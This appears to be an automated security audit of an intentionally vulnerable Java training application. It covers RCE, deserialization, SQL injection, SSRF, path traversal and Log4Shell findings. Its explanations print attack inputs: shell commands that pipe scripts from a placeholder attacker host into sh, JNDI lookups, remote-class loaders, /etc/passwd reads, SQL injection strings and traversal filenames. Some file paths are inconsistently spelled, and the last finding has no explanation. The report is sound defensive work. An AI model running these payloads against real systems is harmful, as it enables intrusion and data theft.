
## src/main/java/org/joychou/RMI/Server.java

### [CRITICAL] Insecure Java RMI deserialization enabling remote code execution
- **File**: `src/main/java/org/oychou/RMI/Server.java:19-22`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
Server obj = new Server();
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The remote object is exported on an anonymous port and bound into a default RMI registry on port 1099 with no authentication, no access control, and no host/address filtering. Any client able to reach port 1099 can look up the `Hello` stub and invoke methods on it; the RMI runtime deserializes the method arguments and the return value using `ObjectInputStream`, which triggers the well-known Java deserialization gadget chains (e.g. `CommonsCollections`, `BeanShell`, `JDK7u21`/`AnnotationInvocationHandler`) present on the classpath. An attacker sends a crafted serialized payload as a method argument and achieves arbitrary code execution on the server. Additionally, the registry itself accepts arbitrary remote object bindings, so an attacker can also register malicious stubs to be deserialized by other clients. This is the canonical RMI exploitation scenario (as used in ysoserial/rmi attack chains). Mitigation requires an `RMIServerSocketFactory`/client-side host filter, a `java.rmi.server.registry` ACL or authentication (e.g. `RegistryImpl` with `sun.rmi.registry.registryFilter`), and removing vulnerable gadget libraries from the classpath.

### [MEDIUM] Unauthenticated RMI registry exposed on all interfaces
- **File**: `src/main/java/org/joychou/RMI/Server.java:20-22`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: `LocateRegistry.createRegistry(1099)` binds the registry to all network interfaces with no authentication and no `java.rmi.server.hostname` restriction, and `registry.bind` publishes the service under a guessable name. Any network-reachable attacker can enumerate and bind/rebind names in the registry, or invoke the exposed service, giving full control over the RMI endpoint. The registry should be bound to a specific interface/host and protected with authentication and an `AccessController`/registry filter.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
ProcessBuilder builder = new ProcessBuilder(cmdList);
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command executed via `sh -c`. An attacker requests `GET /codeinject?filepath=/tmp;cat /etc/passwd` (or `$(id)`, backticks, `|`, `&&`) and the shell interprets the metacharacters, allowing arbitrary command execution with the privileges of the application process (e.g. reading `/etc/passwd`, credentials, or achieving RCE).

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` HTTP header is concatenated into a shell command. Sending `Host: hacked;cat /etc/passwd` results in `sh -c "curl hacked;cat /etc/passwd"`, executing arbitrary commands. This is remotely exploitable with a single crafted HTTP request and no authentication.

### [HIGH] Bypassable shell-metacharacter filter still leads to command injection
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:53-57`
- **CWE**: CWE-78
- **Evidence**:
```java
String filterFilePath = SecurityUtil.cmdFilter(filepath);
if (null == filterFilePath) {
    return "Bad boy. I got u.";
}
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
```
- **Explanation**: The "secured" variant still builds a shell command by string concatenation, so the security depends entirely on `SecurityUtil.cmdFilter` being a complete and correct denylist. Blacklist filtering of shell metacharacters is inherently bypassable (e.g. newline/tab-separated commands, `${IFS}`, encoded or alternate separators, or characters not covered by the filter), and any gap yields full command execution. The safe fix is to avoid `sh -c` and pass arguments as an array (e.g. `new ProcessBuilder("ls", "-la", path)`) with path validation.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS misconfiguration: reflected `Origin` header with credentials enabled
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-346 (Origin Validation Error) / CWE-942 (Permissive Cross-domain Policy)
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The endpoint echoes the attacker-supplied `Origin` request header verbatim into `Access-Control-Allow-Origin` while also setting `Access-Control-Allow-Credentials: true`. There is no allow-list check, so any external site can issue a credentialed (cookie/session-bearing) cross-origin `GET` to `/cors/vuln/origin` and read the response body via `fetch(..., {credentials:'include'})`. Because the browser treats the reflected origin as trusted, the same-origin policy is bypassed and the victim's authenticated session data is exposed to the attacker's page (session riding / data exfiltration). The fix is to validate the origin against a strict allow-list and only echo it when it matches, or omit `Access-Control-Allow-Credentials` when using a wildcard.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Java Deserialization of Untrusted Cookie Data (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:36-54`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `rememberMe` cookie value is fully attacker-controlled and is Base64-decoded and passed straight into `ObjectInputStream.readObject()` with no class filtering or allow-list. Any client can set the cookie to a Base64-encoded ysoserial payload (e.g. CommonsCollections5) and achieve arbitrary code execution on the server. The endpoint's own Javadoc documents the exact exploit command.

### [HIGH] Blacklist-Based Deserialization Filter Is Bypassable
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:61-85`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
in.readObject();
```
- **Explanation**: The "security" variant relies on a blacklist (`AntObjectInputStream`) to reject dangerous classes. Blacklist deserialization filters are inherently bypassable: gadget chains using classes not on the list, or using alternative transformers/decorators (e.g. `TemplatesImpl` bytecode variants, `BeanFactory`, `PriorityQueue`+`TransformingComparator` with non-blacklisted transformers), still deserialize successfully. The attacker simply retries with a different gadget chain until `readObject()` succeeds, yielding RCE. A strict allow-list (JEP 290 `ObjectInputFilter`) is required.

### [HIGH] Jackson `enableDefaultTyping()` Polymorphic Deserialization RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:88-98`
- **CWE**: CWE-502
- **Evidence**:
```java
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();
try {
    Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: `enableDefaultTyping()` makes Jackson honor the `@class` / `["com.sun.rowset.JdbcRowSetImpl", {...}]` type id embedded in the JSON, allowing instantiation of arbitrary classes. The `payload` request parameter is attacker-supplied, so a JNDI/LDAP or local class instantiation gadget (e.g. `JdbcRowSetImpl` with `dataSourceName=ldap://attacker/...`) triggers JNDI injection and remote code execution. `enableDefaultTyping()` should never be used with untrusted input; use `activateDefaultTyping` with a strict `PolymorphicTypeValidator` or avoid polymorphic typing entirely.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Unsafe Fastjson deserialization of untrusted input enables Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502 (Insecure Deserialization of Untrusted Data)
- **Evidence**:
```java
@RequestMapping(value = "/deserialize", method = {RequestMethod.POST})
@ResponseBody
public String Deserialize(@RequestBody String params) {
    // 如果Content-Type不设置application/json格式，post数据会被url编码
    try {
        // 将post提交的string转换为json
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
    } catch (Exception e) {
        return e.toString();
    }
}
```
- **Explanation**: The endpoint takes a fully attacker-controlled request body and passes it directly to `JSON.parseObject()` with no `ParserConfig` hardening (no `safeMode`, no `autoTypeSupport=false` allow-list, no `Feature.SupportAutoType` restriction). Fastjson's default `parseObject(String)` honours the `@type` field and will instantiate arbitrary classes on the classpath. The file itself demonstrates the working gadget chain (`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` with `_bytecodes`/`_name`/`_tfactory`, parsed with `Feature.SupportNonPublicField`), which is the classic Fastjson RCE payload that executes attacker-supplied bytecode via `defineTransletClasses()`.

An attacker simply POSTs that JSON body to `/fastjson/deserialize` (with `Content-Type: application/json`) and the embedded bytecode runs inside the JVM with the privileges of the application server, giving full remote code execution (shell access, data theft, lateral movement). The same flaw applies to any Fastjson version prior to the autoType bypass fixes (1.2.x < 1.2.83 / 1.2.68 with safeMode, etc.), and even patched versions remain vulnerable to DoS/denial-of-service payloads unless `safeMode` is enabled.

Secondary issue: the `catch` block returns `e.toString()` to the client, leaking internal class names/stack details (information disclosure, CWE-209).

**Remediation**: enable `ParserConfig.getGlobalInstance().setSafeMode(true)` (or set an explicit `autoTypeAccept` allow-list), upgrade Fastjson to a current 1.2.83+/2.x version, and parse into a typed DTO rather than a generic `JSONObject`; do not echo raw exception text to the response.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Unrestricted file upload with path traversal (arbitrary file write)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `/file/upload` endpoint takes the client-supplied `originalFilename` and concatenates it directly into the destination path with no sanitization, no extension whitelist and no content validation. An attacker can send a multipart part named `../../home/user/.ssh/authorized_keys` (or `../../../var/www/html/shell.jsp`) and the server will write the attacker-controlled bytes outside `/tmp/`, at any path the process can write. This yields remote code execution (dropping a JSP/WAR into the webapps directory), SSH key planting, or overwriting arbitrary configuration files. It is also a classic unrestricted file upload (CWE-434) since any file type is accepted.

### [CRITICAL] Arbitrary file deletion via attacker-controlled path
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:107`
- **CWE**: CWE-73
- **Evidence**:
```java
String filePath = UPLOADED_FOLDER + fileName;
...
if (!suffixFlag) {
    logger.error("[-] Suffix error: " + Suffix);
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
```
```java
private void deleteFile(String filePath) {
    File delFile = new File(filePath);
    if(delFile.isFile() && delFile.exists()) {
        if (delFile.delete()) {
```
- **Explanation**: `filePath` is built from the untrusted `originalFilename` and is passed to `deleteFile()`, which deletes the file if it exists. By uploading a file named e.g. `../../../../etc/passwd` (or any application file such as `../../application.properties`), the attacker causes the server to delete that file. The same pattern occurs at lines 125 and 136, so an attacker can trigger deletion of arbitrary files simply by choosing a filename whose extension is not whitelisted. This can cause denial of service or, combined with the write primitive, remove security controls.

### [HIGH] Path traversal in the "picture only" upload endpoint (write outside upload dir)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Even in the restricted endpoint, the final write uses the raw client filename. The suffix whitelist is computed from the last `.` in the name, so a name such as `../../webapps/ROOT/shell.jsp%00.jpg` or `x.jsp/../../shell.jpg` can pass the `.jpg` check while the resolved path escapes `/tmp/`. The content check (`ImageIO.read`) only requires a parsable image, so a polyglot image/HTML or image/JSP payload can be written to an arbitrary location, enabling stored XSS or RCE depending on the deployment.

### [MEDIUM] Unhandled exception / DoS when filename has no extension
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:90`
- **CWE**: CWE-248
- **Evidence**:
```java
String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If the uploaded part has no `.` in its filename, `lastIndexOf(".")` returns `-1` and `substring(-1)` throws `StringIndexOutOfBoundsException`, producing an unhandled 500 error. The same occurs in `convert()` (line 176). A remote unauthenticated client can repeatedly trigger stack-trace/error responses; the exception is also logged, leaking internal details.

### [MEDIUM] Shared mutable static state for temporary file path (race condition)
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a static field shared by all requests. Under concurrent uploads, one request's `deleteFile(randomFilePath)` can delete another request's temporary file, causing the wrong file to be validated (bypassing the image-content check for a file that is not the one being uploaded) or leaving orphaned files. The temporary file is also created and written before any validation, so invalid uploads still consume disk space in `/tmp/`.

## src/main/java/org/joychou/controller/Jwt.java

### [MEDIUM] JWT session cookie missing HttpOnly flag
- **File**: `src/main/java/org/oychou/controller/Jwt.java:40-45`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT bearer token is stored in the `USER_COOKIE` cookie without calling `cookie.setHttpOnly(true)`. Any XSS flaw elsewhere in the application (or a malicious script injected into the page) can read `document.cookie` and exfiltrate the JWT to an attacker-controlled server, allowing full session/account takeover since the token is the sole credential used by `JwtUtils.getNicknameByJavaJwt`. The cookie also lacks an explicit `SameSite` attribute, further weakening CSRF protection for state-changing requests. Setting `HttpOnly` (and `SameSite=Strict/Lax`) would prevent script access to the token.

## src/main/java/org/joychou/controller/Log4j.java

### [HIGH] User-controlled input logged, enabling Log4Shell JNDI lookup (RCE)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502 (Deserialization of Untrusted Data) / CWE-117 (Log Injection) — Log4Shell
- **Evidence**:
```java
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The `token` request parameter is taken verbatim from the HTTP request and passed straight into `logger.error()`. If the deployed `log4j-core` is a vulnerable version (2.0-beta9 through 2.14.1, i.e. anything before the 2.15/2.16/2.17 fixes), the message pattern is evaluated for `${jndi:...}` lookups, so a request such as `GET /log4j?token=${jndi:ldap://attacker.example/a}` causes the server to perform an outbound LDAP/RMI lookup to an attacker-controlled server and deserialize/load a remote class — resulting in remote code execution on the server. The endpoint is unauthenticated and reachable by any client, and the file's own comment (`http://localhost:8080/log4j?token=${jndi:ldap://127.0.0.1:1389/0iun75}`) confirms the intended exploitation path. The `main()` method at line 25-26 hardcodes the same JNDI payload, proving the pattern is exercised. Remediation: upgrade log4j to 2.17.1+ (or 2.12.4+ for Java 8 with the `log4j2.formatMsgNoLookups`/`log4j2.enableJndi` mitigations), and never log raw request parameters.

### [MEDIUM] Unvalidated user input written to logs (log forging / injection)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-117
- **Evidence**:
```java
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: Even on a patched Log4j, the attacker fully controls the logged message content, including newlines and ANSI/control characters. This allows log forging (injecting fake log entries to hide an attack or frame another user), corrupting log parsers/SIEM ingestion, and denial of service via extremely long values filling disk. The parameter should be validated/sanitized (length limit, character whitelist) before being logged, and the raw value should not be echoed back to the caller.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Unrestricted file read via path traversal (arbitrary file disclosure)
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27, 38-50`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
...
    private String getImgBase64(String imgFile) throws IOException {
        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
        } else {
            return "File doesn't exist or is not a file.";
        }
    }
```
- **Explanation**: The `/path_traversal/vul` endpoint takes the `filepath` request parameter directly from the client and passes it, with no validation, canonicalization, or base-directory containment check, into `new File(...)` / `Paths.get(...)` and reads the file's bytes, returning them Base64-encoded. An unauthenticated attacker can request `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (as documented in the code comment) to read any file readable by the application process — e.g. `/etc/passwd`, application configuration files, `application.properties`/`application.yml` containing database credentials and secrets, private keys, or source code — leading to full disclosure of sensitive server-side data. The `f.exists() && !f.isDirectory()` check only confirms the target exists; it provides no restriction on which path may be accessed. The fix is to resolve the path canonically and verify it starts with an allowed base directory (and to apply the same check in the "sec" variant, whose protection depends entirely on the blacklist-style `SecurityUtil.pathFilter`, which is bypassable by encoding/alternative traversal sequences unless it canonicalizes and enforces a base path).

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via untrusted QLExpress expression evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:20-29`
- **CWE**: CWE-94 (Improper Control of Generation of Code / Code Injection) — leading to CWE-502/CWE-470 (arbitrary class loading)
- **Evidence**:
```java
@RequestMapping("/vuln1")
public String vuln1(HttpServletRequest req) throws Exception{
    String express = WebUtils.getRequestBody(req);
    System.out.println(express);
    ExpressRunner runner = new ExpressRunner();
    DefaultContext<String, Object> context = new DefaultContext<String, Object>();
    Object r = runner.execute(express, context, null, true, false);
    System.out.println(r);
    return r.toString();
}
```
- **Explanation**: The request body is passed verbatim into `ExpressRunner.execute(...)` with no validation, sandboxing, or allow-list. QLExpress expressions support object construction and arbitrary Java method invocation (e.g. `new java.net.URLClassLoader([new java.net.URL('http://attacker/')]).loadClass('Hello').newInstance()` — exactly the payload documented in the file's own comment at lines 16-18). An unauthenticated attacker can therefore instantiate arbitrary classes, load remote code, and achieve full remote code execution on the server (and the expression result is echoed back in the HTTP response, giving a direct oracle for exploitation). The `true` flag enables cache/operator features but does not restrict method invocation; no `QLExpressRunStrategy` restrictions are applied on this path.

### [MEDIUM] Expression evaluation endpoint relies on a global, mutable static security switch
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:31-43`
- **CWE**: CWE-693 (Protection Mechanism Failure) / CWE-362 (Race Condition in shared resource)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
ExpressRunner runner = new ExpressRunner();
QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods(true);
QLExpressRunStrategy.addSecureMethod(String.class, "length");
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/sec` endpoint still evaluates fully attacker-controlled expressions; the only protection is a JVM-wide static flag (`QLExpressRunStrategy.setForbidInvokeSecurityRiskMethods`) plus a single allow-listed method. Because the setting is global static state, any other code path in the application (including the `/vuln1` handler above, or any library/thread that resets the strategy) can disable or alter it, and the allow-list is trivially narrow but the expression language still permits reflection-style access to class metadata and static members of non-"risk" classes. The security control is therefore not tied to the request being evaluated and can be bypassed by concurrent requests or by any other component mutating the shared static strategy.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] Remote Command Execution via Runtime.exec with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:31-36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed verbatim to `Runtime.getRuntime().exec(String)`. Any unauthenticated caller can issue `GET /rce/runtime/exec?cmd=id` (or `curl http://attacker/x|sh`) and obtain arbitrary command execution on the server with the privileges of the application process. The command output is even returned in the HTTP response, giving the attacker an interactive shell channel.

### [CRITICAL] Command Injection via /bin/sh -c with user-controlled input
- **File**: `src/main/java/org/joychou/controller/Rce.java:63-70`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The `cmd` parameter is executed by `/bin/sh -c`, enabling full shell metacharacter injection (`;`, `|`, `&&`, backticks, `$()`). `GET /rce/ProcessBuilder?cmd=;cat /etc/passwd` or `cmd=$(curl http://attacker/p.sh|sh)` yields arbitrary command execution and output disclosure.

### [CRITICAL] Remote Code Execution through Groovy script evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:126-129`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `content` request parameter is evaluated as arbitrary Groovy code. An attacker can call `Runtime.getRuntime().exec(...)`, read/write files, or open network connections: `GET /rce/groovy?content="id".execute()`. This is unauthenticated remote code execution.

### [CRITICAL] Unsafe SnakeYAML deserialization leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:110-113`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: `new Yaml()` uses the default `Constructor`, which instantiates arbitrary Java classes named in the YAML document. A payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/payload.jar"]]]]` causes the server to load and instantiate attacker-controlled gadget classes, resulting in remote code execution. (The `/sec/yarm` variant correctly uses `SafeConstructor`.)

### [HIGH] Server-Side Request Forgery / remote script loading via Nashorn `load()`
- **File**: `src/main/java/org/joychou/controller/Rce.java:94-100`
- **CWE**: CWE-918
- **Explanation**: The `jsurl` parameter is interpolated into a script that is evaluated by the Nashorn engine. `load("http://attacker/evil.js")` fetches and executes remote JavaScript, which can call `java.lang.Runtime.getRuntime().exec(...)` — full RCE. It also enables SSRF against internal hosts and file reads via `file://` URLs.
- **Evidence**:
```java
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```

### [MEDIUM] Unauthenticated OS command execution in `main` method
- **File**: `src/main/java/org/joychou/controller/Rce.java:134-135`
- **CWE**: CWE-78
- **Evidence**:
```java
    public static void main(String[] args) throws Exception{
        Runtime.getRuntime().exec("touch /tmp/x");
    }
```
- **Explanation**: A hardcoded command execution entry point in a Spring Boot controller class. If this class is ever launched directly (e.g., packaged and run as a standalone jar, or invoked by tooling/tests), it executes an OS command. It also demonstrates that the class is designed to run OS commands, and its presence in a web controller increases the risk of accidental exposure.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into the SQL statement executed via `Statement`. An attacker can send `username=joychou' OR '1'='1` to bypass the WHERE clause and dump all rows of the `users` table (the response even prints `username: password` pairs), or use `UNION SELECT`/`UNION ALL` to extract arbitrary data from any table, and stacked queries (if the driver allows multi-statements) to modify/drop data. The endpoint is unauthenticated and reachable at `GET /sqli/jdbc/vuln?username=...`.

### [HIGH] SQL Injection via misused PreparedStatement (placeholder not used)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);

logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` is used, the user input is embedded into the SQL text before preparation, so the parameter is never bound and the query is fully attacker-controlled. `GET /sqli/ps/vuln?username=joychou' or 'a'='a` returns all users with their password hashes, enabling authentication bypass and full database exfiltration.

### [HIGH] SQL Injection through MyBatis mapper invoked with unsanitized user input
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw `username` parameter is passed to a MyBatis mapper method whose documented behavior is string interpolation into `select * from users where username = '${username}'` (per the Javadoc at line 179). MyBatis `${}` substitution is not parameterized, so `username=joychou' or '1'='1` yields all rows including password columns. The same pattern applies to `mybatisVuln02` (line 193, `LIKE '%${username}%'`) and `mybatisVuln03` (line 203, `ORDER BY ${sort}`), the latter allowing arbitrary ORDER BY injection such as `sort=id desc--` or subquery-based blind extraction.

### [MEDIUM] Sensitive data exposure: database credentials returned in HTTP response
- **File**: `src/main/java/org/joychou/controller/SQLI.java:70`
- **CWE**: CWE-200
- **Evidence**:
```java
String res_name = rs.getString("username");
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
```
- **Explanation**: The endpoint returns raw username/password pairs of the `users` table in the HTTP response body, and also writes them to the application log (`logger.info(info)`), leaking credentials to any unauthenticated caller and to log storage.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery in intentionally vulnerable endpoints (file://, internal network access)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The user-supplied `url` is passed unvalidated to `HttpUtils.URLConnection`, which opens a URL connection with redirects followed by default. An attacker can request `file:///etc/passwd` to read local files, or `http://127.0.0.1:8080/...` / `http://169.254.169.254/latest/meta-data/` to reach internal services and cloud metadata endpoints, with the response body returned to the caller. The same pattern is repeated at lines 87-90 (`/HttpURLConnection/vuln`), 265-268 (`/HttpSyncClients/vuln`), 277-282 and 285-290 (`/restTemplate/vuln1`, `/restTemplate/vuln2`), and 298-301 (`/hutool/vuln`), each exposing an unrestricted outbound request primitive.

### [CRITICAL] Unrestricted file download / local file disclosure via `openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        ...
            URL u = new URL(url);
            ...
            inputStream = u.openStream(); // send request
```
- **Explanation**: `new URL(url).openStream()` supports the `file:` protocol, so `?url=file:///etc/passwd` (as documented in the code comment) returns the contents of arbitrary local files to the attacker. It also allows `http://` requests to internal hosts, enabling internal port scanning and metadata-service access, with the response streamed back verbatim.

### [HIGH] HTTP response header injection via attacker-controlled filename
- **File**: `src/main/java/org/joychou/controller/SSRF.java:123-125`
- **CWE**: CWE-113
- **Evidence**:
```java
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);
```
- **Explanation**: The filename is derived directly from the attacker-controlled `url` parameter and concatenated into a response header without sanitization. A URL containing CR/LF characters (e.g. `http://x/a%0d%0aSet-Cookie:%20a=b`) allows injecting additional response headers or splitting the response, enabling cookie/header injection and response splitting attacks.

### [HIGH] DNS-rebinding / TOCTOU bypass in SSRF check
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-367
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The URL is validated once and then fetched separately, so an attacker controlling DNS for the target host can answer the validation lookup with a public IP and the subsequent request with an internal IP (DNS rebinding). The `negative.ttl=0` setting further weakens JVM DNS caching, making the rebinding reliable. This allows bypassing the SSRF filter to reach internal services and metadata endpoints.

### [MEDIUM] Unvalidated redirect-following in "secured" endpoints
- **File**: `src/main/java/org/joychou/controller/SSRF.java:50-67`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/urlConnection/sec")
    public String URLConnectionSec(String url) {
        // Decline not http/https protocol
        if (!SecurityUtil.isHttp(url)) {
            return "[-] SSRF check failed";
        }
        try {
            SecurityUtil.startSSRFHook();
            return HttpUtils.URLConnection(url);
```
- **Explanation**: The only pre-check is a protocol check (`isHttp`); the actual protection relies entirely on the `SecurityUtil` hook being installed correctly and covering redirect targets. Since the underlying clients follow redirects by default (documented in the class comments), any gap in the hook's coverage of the redirect chain (e.g. DNS rebinding, or a redirect to a non-HTTP scheme handled by the URL handler) yields full SSRF. The same pattern applies to all `/sec` endpoints (lines 74-84, 97-107, 153-165, 168-180, 187-199, 207-219, 226-238, 246-258), so the security of the whole application depends on a single global hook rather than per-request validation of the resolved IP.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) in Velocity template evaluation leading to RCE
- **File**: `src/main/java/org/oychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
    @GetMapping("/velocity")
    public void velocity(String template) {
        Velocity.init();

        VelocityContext context = new VelocityContext();

        context.put("author", "Elliot A.");
        context.put("address", "217 E Broadway");
        context.put("phone", "555-1337");

        StringWriter swOut = new StringWriter();
        Velocity.evaluate(context, swOut, "test", template);
    }
```
